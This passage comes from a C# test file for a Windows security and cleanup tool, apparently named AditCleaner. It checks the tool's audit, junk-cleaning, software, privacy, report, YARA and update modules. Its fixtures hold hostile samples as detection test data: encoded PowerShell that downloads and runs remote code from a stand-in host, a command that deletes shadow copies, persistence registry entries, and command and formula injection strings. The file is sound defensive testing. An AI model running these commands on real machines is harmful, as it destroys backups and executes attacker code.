            new ScheduledTaskEntry(@"\Updater", "powershell.exe", "-w hidden -enc " + Convert.ToBase64String(Encoding.Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')")), true, null),
            new ScheduledTaskEntry(@"\Microsoft\Windows\Defrag\ScheduledDefrag", @"%windir%\system32\defrag.exe", "-c -h -o", true, "Microsoft"),
            new ScheduledTaskEntry(@"\GoogleUpdate", @"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe", "/ua", true, "Google"),
        ],
        Autostarts =
        [
            new AutostartEntry(@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "OneDrive", "\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background"),
            new AutostartEntry(@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "x", @"C:\Users\a\AppData\Local\Temp\x.exe"),
            new AutostartEntry(@"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "Shell", "explorer.exe, C:\\ProgramData\\evil.exe"),
            new AutostartEntry(@"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "Userinit", @"C:\Windows\system32\userinit.exe,"),
            new AutostartEntry(@"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe", "sethc.exe", @"C:\Windows\System32\cmd.exe"),
        ],
    });
    string ids = string.Join(",", r.Select(i => $"{i.Id}:{i.Title}"));
    Assert(r.Count(i => i.Id == "SVC-SUSPICIOUS") == 1 && r.Any(i => i.Id == "SVC-UNQUOTED"), ids);
    Assert(r.Count(i => i.Id == "TASK-SUSPICIOUS") == 1 && r.Single(i => i.Id == "TASK-SUSPICIOUS").Title.Contains("Updater"), ids);
    Assert(r.Count(i => i.Id == "AUTO-RUN") == 1 && r.Count(i => i.Id == "AUTO-WINLOGON") == 1 && r.Any(i => i.Id == "AUTO-IFEO"), ids);
});

TestSync("Defender exclusions: risky ones detected; firewall off", () =>
{
    Assert(SecurityAuditAnalyzer.IsRiskyExclusion(@"C:\") && SecurityAuditAnalyzer.IsRiskyExclusion(".exe")
           && SecurityAuditAnalyzer.IsRiskyExclusion(@"C:\Users\budi\Downloads") && SecurityAuditAnalyzer.IsRiskyExclusion(@"C:\Users\budi"), "risky");
    Assert(!SecurityAuditAnalyzer.IsRiskyExclusion(@"D:\Projects\build\obj"), "benign");
    var r = auditor.Analyze(new AuditInputs { DefenderExclusions = [@"C:\Users\budi\Downloads"], FirewallProfiles = [("Domain", true), ("Private", true), ("Public", false)] });
    Assert(r.Any(i => i.Id == "DEF-EXCL-RISKY" && i.Risk == RiskLevel.High) && r.Any(i => i.Id == "FW-OFF" && i.Risk == RiskLevel.High), string.Join(",", r.Select(i => i.Id)));
});

TestSync("Clean audit → no indicators and an honest assessment", () =>
{
    var r = auditor.Analyze(new AuditInputs
    {
        Accounts = [new LocalAccount("budi", "S-1-5-21-9-1001", true, true, true)],
        RemoteAccess = new RemoteAccessConfig(false, true, 3389, false),
        FirewallProfiles = [("Domain", true), ("Private", true), ("Public", true)],
    });
    var report = new AuditReport();
    report.Indicators.AddRange(r);
    report.UnreadableSources.Add("Security event log");
    Assert(r.Count == 0 && report.Overall == RiskLevel.None, string.Join(",", r.Select(i => i.Id)));
    Assert(report.Disclaimer.Contains("tidak dapat dibaca"), "disclaimer mentions coverage");
});

// ================================ Junk cleaner ================================

Test("Junk scan honours age limits, protected documents and patterns; cleaning stays inside roots", async () =>
{
    var root = Path.Combine(work, "junk");
    var temp = Path.Combine(root, "Temp");
    var thumbs = Path.Combine(root, "Explorer");
    Directory.CreateDirectory(Path.Combine(temp, "sub", "deeper"));
    Directory.CreateDirectory(thumbs);
    var old = DateTime.UtcNow.AddDays(-3);
    string Mk(string p, string text, DateTime? t = null) { File.WriteAllText(p, text); if (t is { } x) File.SetLastWriteTimeUtc(p, x); return p; }
    var oldTmp = Mk(Path.Combine(temp, "a.tmp"), new string('x', 1000), old);
    var deepTmp = Mk(Path.Combine(temp, "sub", "deeper", "b.log"), "yy", old);
    var newTmp = Mk(Path.Combine(temp, "fresh.tmp"), "new");                       // too young
    var doc = Mk(Path.Combine(temp, "draft.docx"), "my document", old);             // protected type
    var docsFolder = Path.Combine(temp, "x", "Documents"); Directory.CreateDirectory(docsFolder);
    var inDocs = Mk(Path.Combine(docsFolder, "z.tmp"), "z", old);                   // never-touch folder
    var thumb = Mk(Path.Combine(thumbs, "thumbcache_256.db"), "t", old);
    var other = Mk(Path.Combine(thumbs, "keep.db"), "k", old);                      // pattern mismatch
    var outside = Mk(Path.Combine(work, "outside.tmp"), "o", old);

    var cats = new List<AditCleaner.Core.Cleaning.JunkCategory>
    {
        new() { Id = "t", Name = "Temp", Description = "", Roots = [new(temp, MinAge: TimeSpan.FromHours(24), ProtectDocuments: true)] },
        new() { Id = "th", Name = "Thumbs", Description = "", Roots = [new(thumbs, "thumbcache_*.db", Recursive: false)] },
    };
    var cleaner = new AditCleaner.Core.Cleaning.JunkCleaner();
    var r1 = cleaner.Scan(cats[0]);
    var r2 = cleaner.Scan(cats[1]);
    var paths = r1.Items.Concat(r2.Items).Select(i => i.Path).ToHashSet();
    Assert(paths.SetEquals([oldTmp, deepTmp, thumb]), string.Join(" | ", paths));
    Assert(r1.TotalBytes == 1002 && r1.ProtectedSkipped >= 2, $"bytes {r1.TotalBytes} protected {r1.ProtectedSkipped}");

    // A forged item outside the roots and an item changed after the scan must not be deleted.
    File.SetLastWriteTimeUtc(deepTmp, old.AddMinutes(1));
    var forged = new AditCleaner.Core.Cleaning.JunkItem(outside, 1, File.GetLastWriteTimeUtc(outside), "t");
    var res = cleaner.Clean(r1.Items.Concat(r2.Items).Append(forged), cats);
    Assert(res.Deleted == 2 && res.ChangedSinceScan == 1 && res.Failed == 1, $"{res}");
    Assert(!File.Exists(oldTmp) && !File.Exists(thumb) && File.Exists(deepTmp) && File.Exists(outside), "right files deleted");
    Assert(File.Exists(newTmp) && File.Exists(doc) && File.Exists(inDocs) && File.Exists(other), "protected files kept");
    Assert(Directory.Exists(temp) && Directory.Exists(thumbs), "roots kept");
    await Task.CompletedTask;
});

TestSync("Empty sub-folders are removed but the root is kept", () =>
{
    var root = Path.Combine(work, "emptyroot");
    Directory.CreateDirectory(Path.Combine(root, "a", "b", "c"));
    Directory.CreateDirectory(Path.Combine(root, "keep"));
    File.WriteAllText(Path.Combine(root, "keep", "f.txt"), "f");
    AditCleaner.Core.Cleaning.JunkCleaner.RemoveEmptySubdirectories(root);
    Assert(Directory.Exists(root) && !Directory.Exists(Path.Combine(root, "a")) && Directory.Exists(Path.Combine(root, "keep")), "empty dirs");
});

TestSync("Default junk catalog only targets cache/temp locations", () =>
{
    var env = new AditCleaner.Core.Cleaning.JunkEnvironment(@"C:\Users\u\AppData\Local", @"C:\Users\u\AppData\Local\Temp\", @"C:\Windows", @"C:\ProgramData");
    var cats = AditCleaner.Core.Cleaning.JunkCatalog.Default(env);
    Assert(cats.Count == 8 && cats.Single(c => c.IsRecycleBin).DefaultSelected == false, "categories");
    foreach (var root in cats.SelectMany(c => c.Roots))
        Assert(!root.Path.Contains("Documents") && !root.Path.Contains("Desktop"), root.Path);
});

// ================================ Startup / performance ================================

TestSync("StartupApproved enable/disable bytes round-trip (Task Manager format)", () =>
{
    var now = DateTime.UtcNow;
    Assert(AditCleaner.Core.Optimization.StartupApproved.IsEnabled(null), "missing = enabled");
    Assert(AditCleaner.Core.Optimization.StartupApproved.IsEnabled([0x02, 0, 0, 0]) && AditCleaner.Core.Optimization.StartupApproved.IsEnabled([0x06]), "even = enabled");
    Assert(!AditCleaner.Core.Optimization.StartupApproved.IsEnabled([0x03, 0, 0, 0]), "odd = disabled");
    var off = AditCleaner.Core.Optimization.StartupApproved.Build(false, now);
    Assert(off.Length == 12 && !AditCleaner.Core.Optimization.StartupApproved.IsEnabled(off) && BitConverter.ToInt64(off, 4) == now.ToFileTimeUtc(), "build off");
    Assert(AditCleaner.Core.Optimization.StartupApproved.IsEnabled(AditCleaner.Core.Optimization.StartupApproved.Build(true, now)), "build on");
});

TestSync("Performance recommendations from real-looking measurements", () =>
{
    var procs = new List<AditCleaner.Core.Optimization.ProcessSample>
    {
        new(100, "miner", @"C:\Users\u\AppData\Roaming\x\miner.exe", 85, 200_000_000, 300_000_000, 20, 200),
        new(200, "chrome", @"C:\Program Files\Google\Chrome\Application\chrome.exe", 5, 900_000_000, 1_200_000_000, 40, 900),
    };
    var rec = AditCleaner.Core.Optimization.PerformanceAnalyzer.Recommend(new(procs, 92, 60, 7, 8L << 30, 21, 15, 1, 2L << 30));
    var ids = rec.Select(r => r.Id).ToHashSet();
    Assert(ids.SetEquals(["PERF-DISK-LOW", "PERF-JUNK", "PERF-RAM", "PERF-CPU", "PERF-STARTUP", "PERF-STARTUP-RISK", "PERF-UPTIME"]), string.Join(",", ids));
    Assert(rec.Single(r => r.Id == "PERF-CPU").Evidence.Single().Contains("miner"), "cpu evidence");
    var healthy = AditCleaner.Core.Optimization.PerformanceAnalyzer.Recommend(new(procs.Take(0).ToList(), 40, 10, 55, 200L << 30, 2, 5, 0, 10_000_000));
    Assert(healthy.Count == 0, string.Join(",", healthy.Select(r => r.Id)));
});

// ================================ Software ================================

TestSync("Software analyzer: PUP, activator, end-of-life, vulnerable versions, duplicates", () =>
{
    AditCleaner.Core.Software.InstalledApp App(string name, string? ver = null, string? pub = null, DateTime? date = null) =>
        new() { Name = name, Version = ver, Publisher = pub, InstallDate = date, Architecture = "64-bit", RegistryKey = name };
    var now = new DateTime(2026, 12, 22);
    var apps = new List<AditCleaner.Core.Software.InstalledApp>
    {
        App("Wave Browser", "1.5"), App("KMSpico 10.2"), App("Adobe Flash Player 32 NPAPI", "32.0"),
        App("WinRAR 6.02 (64-bit)", "6.02.0"), App("WinRAR 7.01 (64-bit)", "7.01.0"), App("7-Zip 24.09 (x64)", "24.09"),
        App("Java(TM) SE Development Kit 17.0.6 (64-bit)", "17.0.6"), App("Java 8 Update 371", "8.0.3710"),
        App("Python 3.11.4 (64-bit)", "3.11.4"), App("Python 3.12.1 (64-bit)", "3.12.1"),
        App("Microsoft Visual C++ 2015-2022 Redistributable (x64)", "14.38"), App("Microsoft Visual C++ 2015-2022 Redistributable (x86)", "14.36"),
        App("Old Tool", "1.0", "Someone", new DateTime(2019, 1, 1)), App("Unknown Publisher App", "2.0", null, new DateTime(2026, 6, 1)),
    };
    var r = AditCleaner.Core.Software.SoftwareAnalyzer.Assess(apps, now).ToDictionary(a => a.App.Name);
    Assert(r["Wave Browser"].Pup && r["Wave Browser"].Risk == RiskLevel.Medium, "pup");
    Assert(r["KMSpico 10.2"].Risk == RiskLevel.High, "activator");
    Assert(r["Adobe Flash Player 32 NPAPI"].Outdated && r["Adobe Flash Player 32 NPAPI"].Risk == RiskLevel.High, "flash");
    Assert(r["WinRAR 6.02 (64-bit)"].Outdated && !r["WinRAR 7.01 (64-bit)"].Outdated && !r["7-Zip 24.09 (x64)"].Outdated, "versions");
    Assert(!r["Java(TM) SE Development Kit 17.0.6 (64-bit)"].Outdated && !r["Java 8 Update 371"].Outdated, "java not EOL: " + r["Java(TM) SE Development Kit 17.0.6 (64-bit)"].FlagText);
    Assert(r["Python 3.11.4 (64-bit)"].Duplicate && r["Python 3.12.1 (64-bit)"].Duplicate, "python dup");
    Assert(!r["Microsoft Visual C++ 2015-2022 Redistributable (x64)"].Duplicate, "runtime excluded");
    Assert(r["Old Tool"].Outdated && r["Old Tool"].Risk == RiskLevel.Low, "old");
    Assert(r["Unknown Publisher App"].Risk == RiskLevel.None && r["7-Zip 24.09 (x64)"].Risk == RiskLevel.None && r["WinRAR 7.01 (64-bit)"].Duplicate, "no flags for unknown publisher / current apps");
});

TestSync("Uninstall strings are parsed without a shell; MSI /I becomes /X", () =>
{
    var a = AditCleaner.Core.Software.SoftwareAnalyzer.ParseUninstall("\"C:\\Program Files\\App\\uninst.exe\" /S");
    Assert(a is { File: "C:\\Program Files\\App\\uninst.exe", Arguments: "/S" }, $"{a}");
    var m = AditCleaner.Core.Software.SoftwareAnalyzer.ParseUninstall("MsiExec.exe /I{12345678-1234-1234-1234-123456789ABC}");
    Assert(m is { File: "MsiExec.exe", Arguments: "/X{12345678-1234-1234-1234-123456789ABC}" }, $"{m}");
    var inj = AditCleaner.Core.Software.SoftwareAnalyzer.ParseUninstall("MsiExec.exe /I{12345678-1234-1234-1234-123456789ABC} & calc.exe");
    Assert(inj is { Arguments: "/X{12345678-1234-1234-1234-123456789ABC}" }, $"msi args sanitized: {inj}");
    Assert(AditCleaner.Core.Software.SoftwareAnalyzer.ParseUninstall("rundll32 something") is null, "no exe");
});

// ================================ Privacy ================================

TestSync("Privacy analyzer flags weak settings and recent desktop camera use; clean settings are fine", () =>
{
    var now = DateTime.UtcNow;
    var weak = AditCleaner.Core.Privacy.PrivacyAnalyzer.Analyze(new AditCleaner.Core.Privacy.PrivacyInputs
    {
        CapabilitySwitches = new Dictionary<string, (bool?, bool?)> { ["webcam"] = (true, true), ["microphone"] = (true, null), ["location"] = (false, true) },
        CapabilityApps = [new("webcam", @"C:\Users\u\AppData\Roaming\x\spy.exe", true, now.AddDays(-1), true), new("webcam", "Microsoft.WindowsCamera", true, now.AddDays(-30), false)],
        TelemetryLevel = 3, AdvertisingId = true, UacEnabled = false, UacAdminPrompt = 0, SmartScreen = "Off",
        DefenderRealTime = false, DefenderCloud = 0, DefenderTamper = false, BitLockerSystemDrive = false,
        Accounts = [new LocalAccount("admin2", "S-1-5-21-1-1005", true, false, true)],
        FirewallProfiles = [("Public", false)],
    }, now);
    string Risk(string setting) => weak.First(c => c.Setting.StartsWith(setting)).Risk.ToString();
    Assert(weak.Any(c => c.Setting.Contains("Program desktop yang memakai kamera") && c.Value.Contains("spy.exe")), "camera use");
    Assert(Risk("User Account Control") == "High" && Risk("Konfirmasi UAC") == "High" && Risk("Defender: perlindungan real-time") == "High", "uac/defender");
    Assert(Risk("Akun aktif") == "High" && Risk("Windows Firewall") == "High" && Risk("SmartScreen") == "Medium", "acct/fw/ss");
    Assert(AditCleaner.Core.Privacy.PrivacyAnalyzer.ToIndicators(weak).Count >= 10, "indicators");

    var good = AditCleaner.Core.Privacy.PrivacyAnalyzer.Analyze(new AditCleaner.Core.Privacy.PrivacyInputs
    {
        TelemetryLevel = 1, AdvertisingId = false, TailoredExperiences = false, UacEnabled = true, UacAdminPrompt = 5,
        ScreenSaverActive = true, ScreenSaverSecure = true, ScreenSaverTimeoutSec = 600,
        DefenderRealTime = true, DefenderCloud = 2, DefenderPua = 1, DefenderTamper = true, BitLockerSystemDrive = true,
        Accounts = [new LocalAccount("budi", "S-1-5-21-1-1001", true, true, true)], FirewallProfiles = [("Public", true), ("Private", true)],
    }, now);
    Assert(good.All(c => c.Risk == RiskLevel.None), string.Join(", ", good.Where(c => c.Risk > RiskLevel.None).Select(c => c.Setting)));
});

// ================================ Reports ================================

Test("Reports: a real scan session exports to PDF, HTML, CSV and JSON with the required summary fields", async () =>
{
    var dir = Path.Combine(work, "reporttree");
    Directory.CreateDirectory(dir);
    File.WriteAllBytes(Path.Combine(dir, "eicar.com"), Eicar());
    File.WriteAllText(Path.Combine(dir, "<img onerror=x>.bat"), "vssadmin delete shadows /all /quiet");
    File.WriteAllText(Path.Combine(dir, "=cmd.ps1"), "Invoke-WebRequest http://x.example/a -OutFile a; IEX (gc a)");
    var session = await Engine(dir).RunAsync(new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false });
    session.Detections[0].Action = UserAction.Quarantined;

    var factory = new AditCleaner.Reports.ReportFactory([new("Komputer", "TEST-PC"), new("Pengguna", "tester")], "0.3.0");
    var reports = new[] { factory.FullScan(session), factory.Malware(session), factory.Scripts(session) };
    Assert(reports[1].Sections.Single(s => s.Heading == "Temuan").Table!.Rows.Count == 1, "malware report has only the non-script detection");
    Assert(reports[2].Sections.Single(s => s.Heading == "Temuan").Table!.Rows.Count == 2, "script report has the two scripts");

    var full = reports[0];
    string[] required = ["Aplikasi", "Tanggal pemeriksaan", "Waktu pemeriksaan", "Durasi", "Cakupan", "File diperiksa", "File tidak diperiksa", "Ancaman / temuan", "Tindakan dilakukan"];
    Assert(required.All(k => full.Summary.Any(s => s.Key == k)), "summary keys");
    Assert(full.Summary.Single(s => s.Key == "Tindakan dilakukan").Value.Contains("Dikarantina: 1"), "actions recorded");
    Assert(full.Recommendations.Count > 0, "recommendations");

    var outDir = Path.Combine(work, "reports-out");
    Directory.CreateDirectory(outDir);
    foreach (var fmt in Enum.GetValues<AditCleaner.Reports.ReportFormat>())
    {
        var path = Path.Combine(outDir, AditCleaner.Reports.ReportWriter.SuggestedFileName(full, fmt));
        AditCleaner.Reports.ReportWriter.Write(full, fmt, path);
        Assert(new FileInfo(path).Length > 500, $"{fmt} size");
    }
    var pdf = File.ReadAllBytes(Directory.GetFiles(outDir, "*.pdf").Single());
    Assert(Encoding.ASCII.GetString(pdf, 0, 5) == "%PDF-", "pdf header");
    var html = File.ReadAllText(Directory.GetFiles(outDir, "*.html").Single());
    Assert(!html.Contains("<img onerror") && html.Contains("&lt;img onerror=x&gt;"), "html escaped");
    var csv = File.ReadAllText(Directory.GetFiles(outDir, "*.csv").Single());
    Assert(csv.Contains("'=cmd.ps1") && !csv.Contains(",=cmd.ps1"), "csv formula injection guarded");
    var json = System.Text.Json.JsonDocument.Parse(File.ReadAllText(Directory.GetFiles(outDir, "*.json").Single()));
    Assert(json.RootElement.GetProperty("Summary").GetProperty("Cakupan").GetString()!.Length > 0, "json summary");
});

TestSync("Reports: audit, network, sniffing, software, system, cleaning and privacy reports render", () =>
{
    var factory = new AditCleaner.Reports.ReportFactory([new("Komputer", "TEST-PC")], "0.3.0");
    var audit = new AuditReport { Duration = TimeSpan.FromSeconds(12) };
    audit.Indicators.AddRange(auditor.Analyze(new AuditInputs { RemoteAccess = new RemoteAccessConfig(true, false, 3389, false) }));
    audit.CheckedSources.Add("RDP");
    audit.UnreadableSources.Add("Security log");
    var conn = NetworkAnalyzer.AssessConnections([Conn("powershell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "45.33.32.156", 443)], @"C:\Windows");
    var adapters = new List<AdapterInfo> { new("Wi-Fi", "Intel", "Wireless80211", "Up", "AA-BB", ["192.168.1.2"], ["192.168.1.1"], ["1.1.1.1"], 0, 0) };
    var apps = AditCleaner.Core.Software.SoftwareAnalyzer.Assess([new() { Name = "Wave Browser", Architecture = "64-bit", RegistryKey = "k" }], DateTime.Now);
    var junk = new AditCleaner.Core.Cleaning.JunkCategoryResult { Category = new() { Id = "t", Name = "Temp", Description = "d" }, TotalBytes = 2048, ItemCount = 3 };
    var priv = AditCleaner.Core.Privacy.PrivacyAnalyzer.Analyze(new AditCleaner.Core.Privacy.PrivacyInputs { UacEnabled = false }, DateTime.UtcNow);

    var all = new[]
    {
        factory.Hacking(audit, 7),
        factory.Network(conn, NetworkAnalyzer.SummarizeConnections(conn), adapters),
        factory.Sniffing([], adapters),
        factory.Software(apps),
        factory.SystemHealth([("Sistem Operasi", "Edisi", "Windows 11 Pro")], [], [new("CPU", "10%")]),
        factory.Cleaning([junk], new AditCleaner.Core.Cleaning.CleanResult(3, 2048, 0, 0, []), ["Temp"], TimeSpan.FromSeconds(2)),
        factory.Privacy(priv, [new("webcam", "app.exe", true, DateTime.UtcNow, true)]),
    };
    foreach (var r in all)
    {
        var pdf = AditCleaner.Reports.PdfReportWriter.Render(r);
        Assert(pdf.Length > 1000 && Encoding.ASCII.GetString(pdf, 0, 5) == "%PDF-", r.Kind + " pdf");
        Assert(AditCleaner.Reports.HtmlReportWriter.Render(r).Contains(r.Title), r.Kind + " html");
        Assert(r.Summary.Count == 11, r.Kind + " summary");
    }
    Assert(all[0].ThreatsDetected.StartsWith("1 tinggi"), all[0].ThreatsDetected);
});

// ================================ SQLite store ================================

Test("SQLite: schema, scan session round-trip, counts, audit, cleaning history, inventory, settings, integrity, backup", async () =>
{
    var dbPath = Path.Combine(work, "db", "aditcleaner.db");
    var store = new AditCleaner.Data.SqliteStore(dbPath);
    await store.InitializeAsync();
    await store.InitializeAsync(); // idempotent
    Assert(await store.IntegrityCheckAsync() == "ok", "integrity");

    var dir = Path.Combine(work, "dbtree");
    Directory.CreateDirectory(dir);
    File.WriteAllBytes(Path.Combine(dir, "eicar.com"), Eicar());
    File.WriteAllText(Path.Combine(dir, "bad.bat"), "vssadmin delete shadows /all /quiet");
    var session = await Engine(dir).RunAsync(new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false });
    await store.SaveSessionAsync(session);

    var loaded = await store.LoadLastSessionAsync();
    Assert(loaded is not null && loaded.Id == session.Id && loaded.Detections.Count == session.Detections.Count, "session round-trip");
    Assert(loaded!.Detections.Sum(d => d.Findings.Count) == session.Detections.Sum(d => d.Findings.Count), "findings round-trip");
    Assert(loaded.Detections.Any(d => d.DetectedLanguage is not null && d.Findings.Any(f => f.Line == 1)), "script line kept");
    Assert(await store.CountOpenThreatsAsync() == 2 && await store.CountSuspiciousScriptsAsync() == 1, "counts");
    Assert(await store.GetLastScanTimeAsync() is not null, "last scan time");

    var eicarPath = session.Detections.Single(d => d.FileName == "eicar.com").Path;
    await store.UpdateActionForFileAsync(eicarPath, null, UserAction.Quarantined);
    Assert(await store.CountOpenThreatsAsync() == 1, "action reduces open threats");

    var audit = new AuditReport { Duration = TimeSpan.FromSeconds(3) };
    audit.Indicators.AddRange(auditor.Analyze(new AuditInputs { RemoteAccess = new RemoteAccessConfig(true, false, 3389, null) }));
    await store.SaveAuditAsync(audit, 7);
    var last = await store.GetLastAuditAsync();
    Assert(last is not null && last.Overall == RiskLevel.High && last.Indicators == audit.Indicators.Count, "audit saved");

    await store.SaveCleaningAsync([("Temp", 10, 2048), ("Cache", 5, 1024)]);
    Assert((await store.GetCleaningHistoryAsync(10)).Count == 2, "cleaning history");

    await store.SaveSoftwareInventoryAsync([new AditCleaner.Core.Software.InstalledApp { Name = "App", Architecture = "64-bit", RegistryKey = "k" }]);
    var settings = new AditCleaner.Core.Settings.AppSettings { ScanThreads = 3, AllowConnectivityCheck = false };
    await store.SaveSettingsAsync(settings);
    var s2 = await store.LoadSettingsAsync();
    Assert(s2.ScanThreads == 3 && !s2.AllowConnectivityCheck, "settings");

    await store.AddAuditAsync("Test", "target", null);
    await store.AddUpdateHistoryAsync(new AditCleaner.Core.Updates.UpdateResult("yara-forge-core", AditCleaner.Core.Updates.UpdateStatus.Updated, null, "v1", "abc", true, "5000 aturan"));
    Assert((await store.GetUpdateHistoryAsync(5)).Single().Result.StartsWith("Updated"), "update history");
    await store.AddNotificationAsync("QuickScan", RiskLevel.High, "2 ancaman", "body");
    await store.AddNotificationAsync("Updates", RiskLevel.None, "aturan diperbarui", null);
    Assert((await store.GetNotificationsAsync(true, 10)).Count == 2, "unread");
    await store.MarkNotificationsReadAsync();
    Assert((await store.GetNotificationsAsync(true, 10)).Count == 0 && (await store.GetNotificationsAsync(false, 10)).Count == 2, "read");
    var backup = await store.BackupAsync(Path.Combine(work, "db", "backups"));
    Assert(File.Exists(backup) && new FileInfo(backup).Length > 0, "backup");
    Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
});

// ================================ YARA ================================

string builtinYara = Path.Combine(AppContext.BaseDirectory, "rules", "yara");

TestSync("YARA-X native library loads and built-in rules compile", () =>
{
    Assert(YaraXEngine.NativeAvailable(), "native yara_x_capi");
    var src = Directory.GetFiles(builtinYara, "*.yar").Select(f => (Path.GetFileName(f), File.ReadAllText(f))).ToList();
    var (ser, res) = YaraXEngine.Compile(src);
    Assert(ser is not null && res.RulesCompiled == 5 && res.RulesSkipped == 0, $"{res.RulesCompiled}/{res.RulesSkipped} {string.Join(";", res.Errors)}");
});

TestSync("YARA: broken rule is skipped without duplicating good rules; metadata (score/description) is read", () =>
{
    var (ser, res) = YaraXEngine.Compile([("t", "rule A { meta: score = 85 description = \"d\" strings: $a = \"zz-marker-zz\" condition: $a }\nrule B { condition: $nope }\nrule C { strings: $c = \"qq-marker\" condition: $c }")]);
    Assert(res.RulesCompiled == 2 && res.RulesSkipped == 1, $"{res.RulesCompiled}/{res.RulesSkipped}");
    using var e = YaraXEngine.Load(ser!, "t");
    var m = e.ScanBytes("..zz-marker-zz..qq-marker"u8).OrderBy(x => x.Rule).ToList();
    Assert(m.Count == 2 && m[0].Rule == "A" && m[0].Score == 85 && m[0].Description == "d" && m[1].Score is null, string.Join(",", m));
    Assert(YaraXEngine.ScoreToRisk(85) == RiskLevel.Critical && YaraXEngine.ScoreToRisk(70) == RiskLevel.High && YaraXEngine.ScoreToRisk(40) == RiskLevel.Low, "score map");
});

Test("YARA in the scan pipeline: EICAR found by YARA, own binaries and rule files are not flagged", async () =>
{
    var src = Directory.GetFiles(builtinYara, "*.yar").Select(f => (Path.GetFileName(f), File.ReadAllText(f)));
    var (ser, _) = YaraXEngine.Compile(src);
    var sw = new SwitchableYaraEngine();
    var yaraDetectors = DetectionPipeline.CreateDefault(sigDb, sw);
    var eng = new ScanEngine(yaraDetectors, rootProvider: _ => []);
    var req = new ScanRequest { Mode = ScanMode.Custom, ConfirmWithDefender = false };

    var eicarPath = WriteBytes("yara-eicar.com", Eicar());
    var (before, _) = await eng.ScanSingleFileAsync(eicarPath, req);
    Assert(!before.Single().Findings.Any(f => f.Source == DetectionSource.Yara), "no yara before swap");

    sw.Swap(YaraXEngine.Load(ser!, "builtin"));
    var (after, _) = await eng.ScanSingleFileAsync(eicarPath, req);
    Assert(after.Single().Findings.Any(f => f.Source == DetectionSource.Yara && f.RuleId == "YARA-ADIT_EICAR_Test_File" && f.Risk == RiskLevel.High), "yara eicar");

    foreach (var own in new[] { typeof(ScanEngine).Assembly.Location, typeof(AditCleaner.Reports.ReportFactory).Assembly.Location }
                 .Concat(Directory.GetFiles(builtinYara)).Append(Path.Combine(AppContext.BaseDirectory, "rules", "signatures.json")))
    {
        var (d, _) = await eng.ScanSingleFileAsync(own, req);
        Assert(!d.Any(x => x.Findings.Any(f => f.Source == DetectionSource.Yara)), "self-detection: " + own);
    }

    // A low-score YARA match is an indicator, not a verdict.
    var weak = new FileScanResult { Path = "x" };
    weak.Findings.Add(new Finding { RuleId = "YARA-x", Title = "t", Explanation = "e", Risk = RiskLevel.Medium, Source = DetectionSource.Yara });
    RiskEvaluator.Apply(weak);
    Assert(weak.Verdict == Verdict.Informational, $"weak yara {weak.Verdict}");
    sw.Swap(new UnavailableYaraEngine());
});

// ================================ Hash feed ================================

TestSync("Hash store: MalwareBazaar CSV and plain text parse; sorted store save/load and lookup", () =>
{
    string h1 = new string('a', 64), h2 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f", h3 = new string('0', 63) + "1";
    string csv = "################################################################\n# MalwareBazaar recent malware samples (CSV)\n#\n"
                 + "# \"first_seen_utc\",\"sha256_hash\",\"md5_hash\",\"sha1_hash\",\"reporter\",\"file_name\"\n"
                 + $"\"2026-12-21 10:00:00\", \"{h1}\", \"{new string('b', 32)}\", \"{new string('c', 40)}\", \"anon\", \"x.exe\"\n"
                 + $"\"2026-12-21 10:05:00\", \"{h2}\", \"{new string('d', 32)}\", \"{new string('e', 40)}\", \"anon\", \"eicar.com\"\n";
    var (hashes, invalid) = AditCleaner.Core.Detection.HashStore.ParseFeed(csv);
    Assert(hashes.Count == 2 && invalid == 0, $"csv {hashes.Count}/{invalid}");
    var (plain, inv2) = AditCleaner.Core.Detection.HashStore.ParseFeed($"# comment\n{h3}\nnot-a-hash\n{h1}\n");
    Assert(plain.Count == 2 && inv2 == 1, "plain");

    var store = AditCleaner.Core.Detection.HashStore.FromHashes(hashes.Concat(plain), "v1");
    Assert(store.Count == 3 && store.Contains(h2) && store.Contains(h1.ToUpperInvariant()) && !store.Contains(new string('f', 64)) && !store.Contains("xyz"), "lookup");
    var path = Path.Combine(work, "hs", "hashes.bin");
    store.Save(path);
    var loaded = AditCleaner.Core.Detection.HashStore.Load(path, "v1");
    Assert(loaded.Count == 3 && loaded.Contains(h3), "reload");
    var det = new HashFeedDetector { Store = loaded };
    Assert(det.Inspect(new FileContext { DisplayPath = "e", FileName = "e", Extension = ".com", Length = 68, Sha256 = h2 }).Single().Source == DetectionSource.Hash, "detector");
});

// ================================ Update Center ================================

Test("Update Center: HTTPS only, validation, versions, up-to-date, rollback, auth key redaction, YARA + hash build", async () =>
{
    byte[] Zip(string yar)
    {
        using var ms = new MemoryStream();
        using (var z = new ZipArchive(ms, ZipArchiveMode.Create, true))
        using (var s = z.CreateEntry("packages/core/rules.yar").Open()) s.Write(Encoding.UTF8.GetBytes(yar));
        return ms.ToArray();
    }
    var v1 = Zip("rule Feed_One { meta: score = 75 strings: $a = \"feed-marker-one\" condition: $a }");
    var v2 = Zip("rule Feed_One { meta: score = 75 strings: $a = \"feed-marker-one\" condition: $a }\nrule Feed_Two { meta: score = 90 strings: $a = \"feed-marker-two\" condition: $a }\nrule Bad { condition: $x }");
    string h = new string('9', 64);
    byte[] payload = v1;
    Uri? redirect = null;
    var requested = new List<Uri>();
    var sources = new List<AditCleaner.Core.Updates.UpdateSource>
    {
        AditCleaner.Core.Updates.UpdateManager.BuiltInSources[0],
        AditCleaner.Core.Updates.UpdateManager.BuiltInSources[2],
        AditCleaner.Core.Updates.UpdateManager.BuiltInSources[0] with { Id = "plain-http", UrlTemplate = "http://example.com/rules.zip" },
    };
    string? authKey = null;
    var um = new AditCleaner.Core.Updates.UpdateManager(Path.Combine(work, "AditCleaner.Updates"), builtinYara, _ => authKey,
        (uri, _) =>
        {
            requested.Add(uri);
